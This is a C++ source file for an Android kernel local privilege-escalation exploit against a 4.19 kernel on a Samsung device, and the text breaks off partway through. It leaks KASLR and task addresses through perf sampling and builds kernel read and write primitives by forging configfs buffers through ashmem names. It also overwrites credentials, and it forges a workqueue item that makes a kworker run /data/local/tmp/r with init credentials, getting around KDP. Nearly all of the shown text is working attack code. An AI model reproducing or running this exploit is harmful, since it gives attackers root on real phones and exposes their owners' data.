#include <csignal>
#include <cstdlib>
#include <unistd.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <sys/uio.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <poll.h>
#include <pthread.h>
#include <linux/perf_event.h>
#include <linux/aio_abi.h>
#include <vector>
#include <string>
#include "const.h"
#include "tools.h"
#include "prim/prim.h"
#include "signal/sig_handler.h"
#include "kslide.h"

// Root-relay files live in /data/local/tmp for the CLI build.  The Android
// app sets WQDIR to its external files dir, which both the app UID and the
// root UMH child can reach.
static std::string g_wqdir = "/data/local/tmp";

// Shared user page also linked into system_wq.  Once process_one_work clears
// work.data, turn the first 32 bytes into the fixed credential header fields
// and let the already-cached current_func call commit_creds(work).
struct wqcred_poll_state {
    volatile unsigned long *page;
    unsigned long expected;
    volatile unsigned long entry_expected;
    volatile unsigned long self_entry;
    volatile unsigned long first_seen;
    volatile int fired;
    volatile int go;
    int cpu;
};
static wqcred_poll_state g_wqcred_state[8];
static void *wqcred_poller(void *arg) {
    wqcred_poll_state *s = (wqcred_poll_state *)arg;
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(s->cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
    while (!__atomic_load_n(&s->go, __ATOMIC_ACQUIRE)) {
        __asm__ __volatile__("yield" ::: "memory");
    }
    // Plain volatile LDR is faster than an LDAR acquire loop; issue a full
    // barrier only after the worker's store becomes visible.
    unsigned long seen;
    // list_del_init happens BEFORE work.data is cleared, and by then
    // worker->current_func has already cached work->func.  Detect the two
    // entry self-pointers and clear the cred uid/gid qwords early, leaving
    // only a single qword store for the critical post-clear window.
    for (;;) {
        unsigned long a = *(volatile unsigned long *)((unsigned char *)s->page + 8);
        unsigned long b = *(volatile unsigned long *)((unsigned char *)s->page + 16);
        if (a == s->self_entry && b == s->self_entry) break;
        if (a == 0 && b == 0) break; // another poller already cleared them
    }
    __atomic_store_n((volatile unsigned long *)((unsigned char *)s->page + 8), 0UL, __ATOMIC_RELAXED);
    __atomic_store_n((volatile unsigned long *)((unsigned char *)s->page + 16), 0UL, __ATOMIC_RELAXED);
    __atomic_store_n((volatile unsigned long *)((unsigned char *)s->page + 24), 0UL, __ATOMIC_RELAXED);
    while ((seen = *(volatile unsigned long *)s->page) == s->expected) { }
    s->first_seen = seen;
    __sync_synchronize();
    // cred layout: usage(4),uid(4).  uid is already zero in the upper dword.
    __atomic_store_n(s->page, 4UL, __ATOMIC_RELEASE);
    __atomic_store_n(&s->fired, 1, __ATOMIC_RELEASE);
    return nullptr;
}

// ---- configfs ARW 常量（Note20U 4.19）----
static const unsigned long FOPS_OWNER = 0x00, FOPS_LLSEEK = 0x08, FOPS_READ = 0x10, FOPS_WRITE = 0x18;
static const unsigned long FOPS_READ_ITER = 0x20, FOPS_WRITE_ITER = 0x28;
static const unsigned long FOPS_IOCTL = 0x48, FOPS_COMPAT_IOCTL = 0x50, FOPS_MMAP = 0x58;
static const unsigned long FOPS_OPEN = 0x68, FOPS_RELEASE = 0x78;
static const unsigned long FOPS_SPLICE_READ = 0xc0, FOPS_SHOW_FDINFO = 0xd8;

static const unsigned long CFG_PAGE = 0x10, CFG_NEEDS_READ_FILL = 0x60;
static const unsigned long CFG_BIN_BUFFER = 0x68, CFG_BIN_BUFFER_SIZE = 0x70, CFG_CB_MAX_SIZE = 0x74;

static const unsigned long CONFIGFS_READ_FILE = 0xffffff8008396054UL;
static const unsigned long CONFIGFS_WRITE_BIN_FILE = 0xffffff8008396554UL;
static const unsigned long ASHMEM_IOCTL = 0xffffff8008f566d4UL;
static const unsigned long ASHMEM_COMPAT_IOCTL = 0xffffff8008f56f64UL;
static const unsigned long ASHMEM_MMAP = 0xffffff8008f56fbcUL;
static const unsigned long ASHMEM_OPEN = 0xffffff8008f5713cUL;
static const unsigned long ASHMEM_RELEASE = 0xffffff8008f571c4UL;
static const unsigned long ASHMEM_SHOW_FDINFO = 0xffffff8008f572c4UL;
static const unsigned long COPY_SPLICE_READ = 0xffffff800831fa64UL;
static const unsigned long ASHMEM_MISC_FOPS = 0xffffff800ad65128UL;  // ashmem_misc + 0x10

#define ASHMEM_NAME_LEN 256
#define ASHMEM_NAME_PREFIX_LEN 11

extern unsigned long leak_my_mm(void);

// perf 泄 KASLR slide（.text 运行时偏移，每次开机变）。参考 cve-2026-43499-419-poc。
static unsigned long perf_text_base(void) {
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof attr);
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = sizeof attr;
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_period = 1;
    attr.sample_type = PERF_SAMPLE_IP;
    attr.disabled = 1;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    int fd = (int)syscall(__NR_perf_event_open, &attr, 0, -1, -1, 0);
    if (fd < 0) { fprintf(stderr, "[perf] open errno=%d\n", errno); return 0; }
    long pg = sysconf(_SC_PAGESIZE);
    size_t len = (size_t)pg * 1025;
    void *b = mmap(NULL, len, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);
    if (b == MAP_FAILED) { fprintf(stderr, "[perf] mmap fail errno=%d\n", errno); close(fd); return 0; }
    struct perf_event_mmap_page *meta = (struct perf_event_mmap_page*)b;
    char *d = (char*)b + pg;
    size_t ds = len - (size_t)pg;
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (int i = 0; i < 200000; i++) sched_yield();
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    uint64_t min_ip = ~0ULL;
    uint64_t head = meta->data_head;
    __sync_synchronize();
    uint64_t tail = 0;
    while (tail < head) {
        struct perf_event_header *h = (struct perf_event_header*)(d + (tail % ds));
        if (h->size < 8 || h->size > ds) break;
        if (h->type == PERF_RECORD_SAMPLE && h->size >= 16) {
            uint64_t ip = *(uint64_t*)(h+1);
            if (ip >= 0xffffff8000000000ULL && ip < min_ip) min_ip = ip;
        }
        tail += h->size;
    }
    close(fd);
    munmap(b, len);
    if (min_ip == ~0ULL) return ~0ULL;  // 失败哨兵（slide=0 是合法值，不能用 0 当失败）
    unsigned long text = (min_ip & ~0x1fffffULL) + 0x80000;
    unsigned long slide = text - 0xffffff8008080000ULL;
    fprintf(stdout, "[perf] min_ip=0x%lx text=0x%lx slide=0x%lx\n", min_ip, text, slide);
    fflush(stdout);
    return slide;
}

// perf 找 current task：sched_yield 触发 __schedule，其 mrs x27,SP_EL1 载入 current，
// 采样 x27 投票取 top1。参考 cve-2026-43499-419-poc 的 perf_task_prctl。
static unsigned long perf_find_task(void) {
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(3, &set);
    sched_setaffinity(0, sizeof(set), &set);
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof attr);
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = sizeof attr;
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_period = 1000;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    attr.sample_regs_intr = (1ULL << 27);   /* 只采 x27 */
    attr.disabled = 1;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    int fd = (int)syscall(__NR_perf_event_open, &attr, getpid(), 3, -1, 0);
    if (fd < 0) { fprintf(stderr, "[task] perf open errno=%d\n", errno); return 0; }
    long pg = sysconf(_SC_PAGESIZE);
    size_t len = (size_t)pg * 1025;
    void *b = mmap(NULL, len, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);
    if (b == MAP_FAILED) { close(fd); return 0; }
    struct perf_event_mmap_page *meta = (struct perf_event_mmap_page*)b;
    char *d = (char*)b + pg;
    size_t ds = len - (size_t)pg;
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (int i = 0; i < 20000; i++) sched_yield();
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    enum { NB = 1 << 13 };
    static uint64_t key[NB];
    static uint32_t cnt[NB];
    memset(key, 0, sizeof key);
    memset(cnt, 0, sizeof cnt);
    uint64_t head = meta->data_head;
    __sync_synchronize();
    uint64_t tail = 0;
    while (tail < head) {
        struct perf_event_header *h = (struct perf_event_header*)(d + (tail % ds));
        if (h->size < 8 || h->size > ds) break;
        if (h->type == PERF_RECORD_SAMPLE && h->size >= 24) {
            unsigned char *p = (unsigned char*)(h + 1);
            p += 16;   /* ip + abi */
            uint64_t reg = *(uint64_t*)p;   /* x27 = current */
            uint32_t hb = (uint32_t)((reg * 2654435761u) >> 21) & (NB - 1);
            for (int k = 0; k < 16; k++) {
                if (key[hb] == 0 || key[hb] == reg) { key[hb] = reg; cnt[hb]++; break; }
                hb = (hb + 1) & (NB - 1);
            }
        }
        tail += h->size;
    }
    close(fd);
    munmap(b, len);
    uint64_t best = 0; uint32_t bestc = 0;
    for (int i = 0; i < NB; i++) {
        if (cnt[i] > bestc) { bestc = cnt[i]; best = key[i]; }
    }
    fprintf(stdout, "[task] current=0x%lx cnt=%u\n", best, bestc);
    fflush(stdout);
    if (best) WAKE_TASK = best;
    return best;
}

// perf 泄 f_chain2 的真实 rt_mutex（futex_pi_state->pi_mutex）地址。
// consumer 的 lock_pi(f_chain2) -> futex_lock_pi -> rt_mutex_slowlock(&pi_mutex)，x20 = lock。
// 反复 lock_pi_timeout(1ms) 让 rt_mutex_slowlock 跑很多次，采样 x20 投票（按 IP 过滤到 rt_mutex_slowlock 内）。
static unsigned long perf_leak_pi_mutex(unsigned long slide) {
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(3, &set);
    sched_setaffinity(0, sizeof(set), &set);
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof attr);
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = sizeof attr;
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_period = 50;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    attr.sample_regs_intr = (1ULL << 19);   /* 只采 x19 = try_to_take_rt_mutex 的 lock */
    attr.disabled = 1;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    int fd = (int)syscall(__NR_perf_event_open, &attr, getpid(), 3, -1, 0);
    if (fd < 0) { fprintf(stderr, "[pimtx] perf open errno=%d\n", errno); return 0; }
    long pg = sysconf(_SC_PAGESIZE);
    size_t len = (size_t)pg * 8193;
    void *b = mmap(NULL, len, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);
    if (b == MAP_FAILED) { fprintf(stderr, "[pimtx] mmap fail errno=%d\n", errno); close(fd); return 0; }
    struct perf_event_mmap_page *meta = (struct perf_event_mmap_page*)b;
    char *d = (char*)b + pg;
    size_t ds = len - (size_t)pg;
    unsigned long base = 0xffffff80081477bcULL + slide;   // try_to_take_rt_mutex 运行时 VA
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    fprintf(stdout, "[pimtx] loop start\n"); fflush(stdout);
    for (int i = 0; i < 200; i++) Prim::getInstance().lock_chain2_timeout(1);
    fprintf(stdout, "[pimtx] loop done\n"); fflush(stdout);
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    enum { NB = 1 << 13 };
    static uint64_t key[NB];
    static uint32_t cnt[NB];
    memset(key, 0, sizeof key);
    memset(cnt, 0, sizeof cnt);
    uint64_t head = meta->data_head;
    __sync_synchronize();
    uint64_t tail = (head > ds) ? (head - ds) : 0;
    enum { NH = 1 << 12 };
    static uint64_t ihash[NH];
    static uint32_t icnt[NH];
    memset(ihash, 0, sizeof ihash);
    memset(icnt, 0, sizeof icnt);
    uint64_t nsamp = 0, ipmin = ~0ULL, ipmax = 0;
    while (tail < head) {
        struct perf_event_header *h = (struct perf_event_header*)(d + (tail % ds));
        if (h->size < 8 || h->size > ds) break;
        if (h->type == PERF_RECORD_SAMPLE && h->size >= 24) {
            uint64_t ip = *(uint64_t*)(h + 1);
            if (ip >= 0xffffff8000000000ULL) {
                nsamp++;
                if (ip < ipmin) ipmin = ip;
                if (ip > ipmax) ipmax = ip;
                uint32_t hb = (uint32_t)((ip * 2654435761u) >> 21) & (NH - 1);
                for (int k = 0; k < 16; k++) {
                    if (ihash[hb] == 0 || ihash[hb] == ip) { ihash[hb] = ip; icnt[hb]++; break; }
                    hb = (hb + 1) & (NH - 1);
                }
            }
            if (ip >= base + 0x18 && ip < base + 0x220) {
                unsigned char *p = (unsigned char*)(h + 1);
                p += 16;   /* ip + abi */
                uint64_t reg = *(uint64_t*)p;   /* x20 = lock */
                uint32_t hb = (uint32_t)((reg * 2654435761u) >> 21) & (NB - 1);
                for (int k = 0; k < 16; k++) {
                    if (key[hb] == 0 || key[hb] == reg) { key[hb] = reg; cnt[hb]++; break; }
                    hb = (hb + 1) & (NB - 1);
                }
            }
        }
        tail += h->size;
    }
    close(fd);
    munmap(b, len);
    fprintf(stdout, "[pimtx] base=0x%lx nsamp=%llu ipmin=0x%lx ipmax=0x%lx\n", base,
            (unsigned long long)nsamp, ipmin, ipmax);
    for (int r = 0; r < 10; r++) {
        uint64_t bi = 0; uint32_t bc = 0;
        for (int i = 0; i < NH; i++) if (icnt[i] > bc) { bc = icnt[i]; bi = ihash[i]; }
        if (bc == 0) break;
        fprintf(stdout, "  top ip=0x%lx cnt=%u\n", bi, bc);
        for (int i = 0; i < NH; i++) if (ihash[i] == bi) { icnt[i] = 0; }
    }
    fflush(stdout);
    uint64_t best = 0; uint32_t bestc = 0;
    for (int i = 0; i < NB; i++) {
        if (cnt[i] > bestc) { bestc = cnt[i]; best = key[i]; }
    }
    fprintf(stdout, "[pimtx] pi_mutex=0x%lx cnt=%u\n", best, bestc);
    fflush(stdout);
    return best;
}
#define ASHMEM_SET_NAME 0x40007701UL  // _IOW(0x77, 1, char[256])

// 把 fake_fops 表写入内核内存（用写原语逐槽写指针）
static void put_fake_fops(unsigned long fake_fops_base) {
    struct slot { unsigned long off; unsigned long val; };
    slot slots[] = {
        {FOPS_OWNER, 0},
        {FOPS_LLSEEK, 0},
        {FOPS_READ, 0},
        {FOPS_WRITE, 0},
        {FOPS_READ_ITER, CONFIGFS_READ_FILE},
        {FOPS_WRITE_ITER, CONFIGFS_WRITE_BIN_FILE},
        {FOPS_IOCTL, ASHMEM_IOCTL},
        {FOPS_COMPAT_IOCTL, ASHMEM_COMPAT_IOCTL},
        {FOPS_MMAP, ASHMEM_MMAP},
        {FOPS_OPEN, ASHMEM_OPEN},
        {FOPS_RELEASE, ASHMEM_RELEASE},
        {FOPS_SPLICE_READ, COPY_SPLICE_READ},
        {FOPS_SHOW_FDINFO, ASHMEM_SHOW_FDINFO},
    };
    Prim &p = Prim::getInstance();
    for (auto &s : slots) {
        // 写 0 用 layout2（无寄生）；写指针用 layout1
        int layout = (s.val == 0) ? 2 : 1;
        p.write_link_direct(fake_fops_base + s.off - kaslr_slide, s.val, layout);
    }
}

// 通过 ashmem SET_NAME 把 name 伪造成 configfs_buffer（零字节逐位补）
static int try_set_ashmem_name_blob(int fd, const unsigned char *blob, size_t len) {
    char name[ASHMEM_NAME_LEN];
    memset(name, 0x41, sizeof(name));
    for (size_t i = 0; i < len; i++) name[i] = blob[i] ? blob[i] : 1;
    name[len] = 0;
    if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return -1;
    for (size_t i = len; i > 0; i--) {
        if (blob[i - 1] == 0) {
            memset(name, 0x41, sizeof(name));
            for (size_t j = 0; j < i - 1; j++) name[j] = blob[j] ? blob[j] : 1;
            name[i - 1] = 0;
            if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return -1;
        }
    }
    return 0;
}

static void put64b(unsigned char *p, size_t off, unsigned long v) { memcpy(p + off, &v, 8); }
static void put32b(unsigned char *p, size_t off, unsigned int v) { memcpy(p + off, &v, 4); }

// configfs 写：设 bin_buffer=目标页基址，pwrite 触发 write_bin_file
static ssize_t configfs_write_once(int fd, unsigned long target, const void *data, size_t len) {
    unsigned char blob[128];
    memset(blob, 0, sizeof(blob));
    unsigned long base = target & ~0x00ffffffUL;  // 16MB 对齐
    off_t pos = (off_t)(target - base);
    unsigned int buffer_size = (unsigned int)(pos + len);
    for (; buffer_size <= 0x02000000U && buffer_size - (pos + len) < 0x200; buffer_size++) {
        if ((buffer_size & 0xff) && ((buffer_size >> 8) & 0xff) && ((buffer_size >> 16) & 0xff)) break;
    }
    put64b(blob, CFG_BIN_BUFFER - ASHMEM_NAME_PREFIX_LEN, base);
    put32b(blob, CFG_BIN_BUFFER_SIZE - ASHMEM_NAME_PREFIX_LEN, buffer_size);
    put32b(blob, CFG_CB_MAX_SIZE - ASHMEM_NAME_PREFIX_LEN, 0);
    if (try_set_ashmem_name_blob(fd, blob, sizeof(blob)) != 0) return -1;
    return pwrite(fd, data, len, pos);
}

// configfs 读：设 page=目标，pread 触发 read_file
static ssize_t configfs_read_once(int fd, unsigned long target, void *data, size_t len) {
    unsigned char blob[128];
    memset(blob, 0, sizeof(blob));
    memset(blob, 1, CFG_PAGE - ASHMEM_NAME_PREFIX_LEN);
    unsigned long page = 0;
    off_t pos = 0;
    for (unsigned long window = len; window < len + 0x10000; window++) {
        unsigned long candidate_pos = 0x6d6873612f766564ULL - window;  // ASHMEM_PREFIX_COUNT - window
        if (target < candidate_pos) continue;
        unsigned long candidate_page = target - candidate_pos;
        int usable = 1;
        for (int i = 0; i < 8; i++) if (!((candidate_page >> (i * 8)) & 0xff)) { usable = 0; break; }
        if (usable) { page = candidate_page; pos = (off_t)candidate_pos; break; }
    }
    if (!page) return -1;
    put64b(blob, CFG_PAGE - ASHMEM_NAME_PREFIX_LEN, page);
    put32b(blob, CFG_NEEDS_READ_FILL - ASHMEM_NAME_PREFIX_LEN, 0);
    if (try_set_ashmem_name_blob(fd, blob, sizeof(blob)) != 0) return -1;
    return pread(fd, data, len, pos);
}

// perf 采样整颗 CPU 拿一批 task_struct 候选（三星 perf 语义是全系统采样）
static std::vector<unsigned long> perf_leak_tasks() {
    std::vector<unsigned long> cands;
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof attr);
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = sizeof attr;
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_period = 2000;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    attr.sample_regs_intr = (1ULL << 32) - 1;
    attr.disabled = 1;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    attr.wakeup_events = 1;
    int fd = (int)syscall(__NR_perf_event_open, &attr, 0, -1, -1, 0);
    if (fd < 0) { fprintf(stderr, "[perf] open errno=%d\n", errno); return cands; }
    long pg = sysconf(_SC_PAGESIZE);
    size_t len = (size_t)pg * 33;
    void *b = mmap(NULL, len, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);
    if (b == MAP_FAILED) { fprintf(stderr, "[perf] mmap errno=%d\n", errno); close(fd); return cands; }
    struct perf_event_mmap_page *meta = (struct perf_event_mmap_page*)b;
    uint8_t *ring = (uint8_t*)b + meta->data_offset;
    size_t rs = meta->data_size;
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    int myuid = getuid();
    for (int i = 0; i < 1200; i++) setuid(myuid);
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    __sync_synchronize();
    uint64_t head = meta->data_head;
    uint64_t tail = 0;
    int nsamp = 0;
    while (tail + sizeof(struct perf_event_header) <= head) {
        struct perf_event_header h;
        uint64_t off = tail & (rs - 1);
        if (off + sizeof(h) <= rs) memcpy(&h, ring + off, sizeof(h));
        else {
            uint8_t bb[sizeof(h)]; size_t f = (size_t)(rs - off);
            memcpy(bb, ring + off, f); memcpy(bb + f, ring, sizeof(h) - f);
            memcpy(&h, bb, sizeof(h));
        }
        if (h.size < sizeof(h) || tail + h.size > head) break;
        if (h.type == PERF_RECORD_SAMPLE) {
            uint64_t pos = tail + sizeof(h);
            uint64_t x21 = 0;
            memcpy(&x21, ring + ((pos + 16 + 21ULL*8) & (rs-1)), 8);
            nsamp++;
            if (x21 >= 0xffffffc000000000ULL && x21 < 0xffffffd000000000ULL) {
                int seen = 0;
                for (auto c : cands) if (c == x21) { seen = 1; break; }
                if (!seen && cands.size() < 96) cands.push_back(x21);
            }
        }
        tail += h.size;
    }
    close(fd);
    munmap(b, len);
    fprintf(stderr, "[perf] samples=%d candidates=%zu\n", nsamp, cands.size());
    return cands;
}

int main() {
    fprintf(stderr, "[main] ENTER\n"); fflush(stderr);
    if (const char *wd = getenv("WQDIR"); wd && *wd) g_wqdir = wd;
    if (access("/system/build.prop", F_OK) == 0) {
        setenv("PAD", "1", 1);
    }
    if (!getenv("SLOT")) setenv("SLOT", "0", 1);
    // 泄露 KASLR slide，然后走滑址路径。
    // PAD_TEST=1 时改用直映射旁路（kaslr_slide = PAD_OFFSET），绕开 slide 泄露。
    if (auto sl = getenv("SLIDE")) {
        kaslr_slide = std::stoul(sl, nullptr, 16);
        Print("main")("SLIDE override = 0x", ultohex(kaslr_slide));
    } else if (getenv("PAD_TEST")) {
        kaslr_slide = PAD_OFFSET;
        Print("main")("PAD_TEST kaslr_slide=PAD_OFFSET=0x", ultohex(kaslr_slide));
    } else if (getenv("PERF_SLIDE")) {
        kaslr_slide = perf_text_base();
        if (kaslr_slide == ~0ULL) { fprintf(stderr, "[main] perf slide leak failed\n"); return 2; }
        Print("main")("perf slide leaked = 0x", ultohex(kaslr_slide));
    } else {
        kaslr_slide = leak_kaslr_slide();
        if (kaslr_slide == 0) {
            Print("main")("slide leak FAILED, abort");
            return 2;
        }
        Print("main")("slide leaked = 0x", ultohex(kaslr_slide));
    }
    init_addrs();

    struct sigaction sa{};
    sa.sa_sigaction = (void (*)(int, siginfo_t *, void *))l11_tramp;
    sa.sa_flags = SA_SIGINFO | SA_ONSTACK;
    sigemptyset(&sa.sa_mask);
    if (sigaction(SIGUSR1, &sa, nullptr) != 0) {
        return 1;
    }

    Prim &p = Prim::getInstance();

    // 注入 spray.cpp 的读回调：读一个内核 u64（读原语 read_link_direct）
    extern unsigned long (*g_read_u64)(unsigned long);
    g_read_u64 = [](unsigned long addr) -> unsigned long {
        std::vector<unsigned long> d;
        Prim::getInstance().read_link_direct(addr, d, 1, 1);
        return d.empty() ? 0 : d[0];
    };
    if (getenv("WQCHECK")) {
        extern unsigned long leak_my_mm(void);
        leak_my_mm();
        perf_find_task();  // sets WAKE_TASK; layout otherwise falls back to INIT_TASK
        unsigned long pool = std::stoul(getenv("WQPOOL"), nullptr, 16);
        unsigned long W = std::stoul(getenv("WQWORK"), nullptr, 16);
        std::vector<unsigned long> d;
        p.read_link_direct(pool + 0x18, d, 3, 1);
        unsigned long next = d.size() > 2 ? d[2] : 0;
        Print("wqcheck")("pool=0x", ultohex(pool), " worklist.next=0x", ultohex(next));
        p.read_link_direct(W + 0x18, d, 1, 1);
        Print("wqcheck")("W+0x18 func=0x", ultohex(d.empty() ? 0 : d[0]),
                         " (expected 0xffffff80081a84f4)");
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("WQPROBE")) {
        // Read-only survey of the real 4.19 workqueue structures using the proven
        // slot-0 read primitive.  Every successful read consumes one scratch slot.
        extern unsigned long leak_my_mm(void);
        unsigned long mm = leak_my_mm();
        unsigned long mytask = perf_find_task();
        Print("wqprobe")("mm=0x", ultohex(mm), " mytask=0x", ultohex(mytask));
        std::vector<unsigned long> d;
        p.read_link_direct(mytask + 0x7f8, d, 1, 1);
        Print("wqprobe")("cred ptr=0x", ultohex(d.empty() ? 0 : d[0]));
        unsigned long lr = 0xffffff800b37e900UL + kaslr_slide;
        p.read_link_direct(lr + 0x18, d, 1, 1);
        unsigned long waiter = d.empty() ? 0 : d[0];
        Print("wqprobe")("lock0=0x", ultohex(lr), " waiter(leftmost)=0x", ultohex(waiter));
        unsigned long syswq_slot = 0xffffff800ac1e6f0UL + kaslr_slide;
        p.read_link_direct(syswq_slot, d, 1, 1);
        unsigned long wq = d.empty() ? 0 : d[0];
        Print("wqprobe")("system_wq slot=0x", ultohex(syswq_slot), " wq=0x", ultohex(wq));
        unsigned long cpu_pwqs = 0, pwq = 0, pool = 0, wl_next = 0;
        if (wq >= 0xffffffc000000000UL && wq < 0xffffffd000000000UL) {
            p.read_link_direct(wq + 0x108, d, 1, 1);
            cpu_pwqs = d.empty() ? 0 : d[0];
            Print("wqprobe")("wq+0x108(cpu_pwqs)=0x", ultohex(cpu_pwqs));
            // cpu_pwqs 是 per-cpu 符号地址，要加 __per_cpu_offset[cpu]。
            // 不能直接读 __per_cpu_offset[0]：layout1 的寄生写会改到 array[1]；
            // 用 target-16/n=3 的位移读法，让 d[2]=offset[0]、寄生写落在数组前面的
            // sysctl_stat_interval 上（无害）。
            p.read_link_direct(0xffffff800ac1ee58UL + kaslr_slide - 16, d, 3, 1);
            unsigned long pcpu0 = d.size() > 2 ? d[2] : 0;
            Print("wqprobe")("__per_cpu_offset[0]=0x", ultohex(pcpu0));
            pwq = cpu_pwqs + pcpu0;
            Print("wqprobe")("candidate cpu0 pwq=0x", ultohex(pwq));
            // wq->cpu_pwqs 是 per-cpu 地址空间里的指针（CPU0 可直接用），位于
            // 内核镜像/per-cpu 区而不是线性映射，所以只要高 32 位为 0xffffff80.. 即可。
            if (pwq >= 0xffffff8000000000UL && pwq < 0xffffffd000000000UL) {
                p.read_link_direct(pwq - 16, d, 3, 1);
                pool = d.size() > 2 ? d[2] : 0;
                Print("wqprobe")("cpu0 pwq=0x", ultohex(pwq), " pool=0x", ultohex(pool));
                if (pool >= 0xffffffc000000000UL && pool < 0xffffffd000000000UL) {
                    p.read_link_direct(pool + 0x18, d, 3, 1);
                    wl_next = d.size() > 2 ? d[2] : 0;
                    Print("wqprobe")("pool=0x", ultohex(pool), " worklist.head=0x", ultohex(pool + 0x20),
                                    " next=0x", ultohex(wl_next));
                }
            }
        }
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("WQROOT")) {
        FSYNC_LOG = true;  // make every primitive milestone survive a watchdog panic
        // 2026-12-19: KDP blocks direct cred writes (slot1 layout2 to cred+4 wedges
        // the CPU before any uid change).  Instead forge a work_struct in W's
        // kernel-stack fpsimd block and queue it on system_wq's CPU0 pool:
        // kworker -> call_usermodehelper_exec_work(fake subprocess_info)
        //         -> kernel_execve("/data/local/tmp/r") with init credentials.
        extern unsigned long leak_my_mm(void);
        unsigned long mm = leak_my_mm();
        unsigned long mytask = perf_find_task();
        Print("wqroot")("mm=0x", ultohex(mm), " mytask=0x", ultohex(mytask));
        std::vector<unsigned long> d;

        // slot 0: seed the first chain and read current->cred (also proves the read).
        p.read_link_direct(mytask + 0x7f8, d, 1, 1);
        unsigned long cred = d.empty() ? 0 : d[0];
        // slot 1: after the first successful chain, LOCK0.waiters.rb_leftmost is
        // the address of the fake waiter in W's kernel stack.
        unsigned long lock0 = 0xffffff800b37e900UL + kaslr_slide;
        p.read_link_direct(lock0 + 0x18, d, 1, 1);
        unsigned long waiter = d.empty() ? 0 : d[0];
        Print("wqroot")("cred=0x", ultohex(cred), " waiter=0x", ultohex(waiter));
        if (waiter < 0xffffff8000000000UL || waiter >= 0xffffffc000000000UL ||
            (waiter & 7)) {
            Print("wqroot")("bad waiter pointer, abort");
            for (;;) pause();
        }

        // Bound system_wq（CPU0）路线：其 worker_pool 是静态 per-cpu 内存，第一槽
        // 链接写已验证可返回；不能用动态分配的 unbound pool（其一槽写会挂死）。
        // slot 2: 位移读 system_wq 全局指针，寄生写只碰前面的 flags，不破坏 highpri。
        p.read_link_direct(0xffffff800ac1e6f0UL + kaslr_slide - 16, d, 3, 1);
        unsigned long wq = d.size() > 2 ? d[2] : 0;
        if (wq < 0xffffffc000000000UL || wq >= 0xffffffd000000000UL) {
            Print("wqroot")("bad system_wq=0x", ultohex(wq));
            for (;;) pause();
        }
        // slot 3: wq->cpu_pwqs(+0x108)（bound wq 不用 dfl_pwq，寄生写落在 +0x110 无碍）。
        p.read_link_direct(wq + 0x108, d, 1, 1);
        unsigned long cpu_pwqs = d.empty() ? 0 : d[0];
        // slot 4: 位移读 __per_cpu_offset[0]（寄生写落在数组前的 sysctl_stat_interval）。
        p.read_link_direct(0xffffff800ac1ee58UL + kaslr_slide - 16, d, 3, 1);
        unsigned long pcpu0 = d.size() > 2 ? d[2] : 0;
        unsigned long pwq = cpu_pwqs + pcpu0;
        Print("wqroot")("system_wq=0x", ultohex(wq), " cpu_pwqs=0x", ultohex(cpu_pwqs),
                        " pcpu0=0x", ultohex(pcpu0), " pwq=0x", ultohex(pwq));
        if (pwq < 0xffffffc000000000UL || pwq >= 0xffffffd000000000UL) {
            Print("wqroot")("bad pwq, abort");
            for (;;) pause();
        }
        // slot 5: shifted read of pwq->pool.
        p.read_link_direct(pwq - 16, d, 3, 1);
        unsigned long pool = d.size() > 2 ? d[2] : 0;
        Print("wqroot")("pool=0x", ultohex(pool));
        if (pool < 0xffffffc000000000UL || pool >= 0xffffffd000000000UL) {
            Print("wqroot")("bad pool, abort");
            for (;;) pause();
        }
        // [proof from __queue_work+0x4d8 disasm, not inferred from field names]
        //   mov x9,pool; ldr x10,[x9,#0x28]!  => x9 = pool+0x28, x10 = *(pool+0x28)
        //   ... ldr x10,[x9,#8]; str new,[x9,#8]; stp x9,x10,[work,#8]
        // list_add_tail(new, head) writes new->next=x9=head and new->prev=*(head+8).
        // Therefore head = &pool->worklist = pool+0x28 (the value overwritten at
